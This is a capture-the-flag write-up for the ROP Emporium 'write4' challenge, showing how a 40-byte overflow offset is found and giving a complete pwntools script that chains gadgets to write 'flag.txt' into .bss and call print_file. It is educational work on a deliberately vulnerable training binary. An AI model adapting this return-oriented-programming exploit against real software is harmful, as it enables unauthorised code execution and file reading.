# write4

{% embed url="https://ropemporium.com/challenge/write4.html" %}

## Recon

<figure><img src="../../../.gitbook/assets/image (20).png" alt=""><figcaption></figcaption></figure>

Given functions in the binary and the linker

<figure><img src="../../../.gitbook/assets/image (21).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (22).png" alt=""><figcaption></figcaption></figure>

We also given a gadget

<figure><img src="../../../.gitbook/assets/image (23).png" alt=""><figcaption></figcaption></figure>

The print\_file function is a function that direclty read then write a file. Then we can print the flag if we set the first argument to 'flag.txt'.

## Exploit steps

{% stepper %}
{% step %}
### Find RIP offsets

We use De Brujin pattern

<figure><img src="../../../.gitbook/assets/image (24).png" alt=""><figcaption></figcaption></figure>

The offset is 40.
{% endstep %}

{% step %}
### Scripting

So what we will do here is try to use the gadget given. We will try to write 'flag.txt' to bss. so string 'flag.txt' to R15 and bss address to R14. then we will call pop rdi gadget to add bss address then return to print\_file@plt.

```python
#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('write4', checksec=False)

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        host = args.HOST or 'localhost'
        port = int(args.PORT or 1337)
        return remote(host, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
continue
'''.format(**locals())

io = start()
rop = ROP(exe)

payload = flat(
        b"A" * 40,
        rop.find_gadget(['pop r14', 'pop r15', 'ret'])[0],
        exe.bss(),
        b"flag.txt",
        exe.sym['usefulGadgets'],
        rop.find_gadget(['pop rdi', 'ret'])[0],
        exe.bss(),
        exe.plt['print_file']
)
io.sendline(payload)

io.interactive()
```
{% endstep %}
{% endstepper %}

## Flag

<figure><img src="../../../.gitbook/assets/image (25).png" alt=""><figcaption></figcaption></figure>
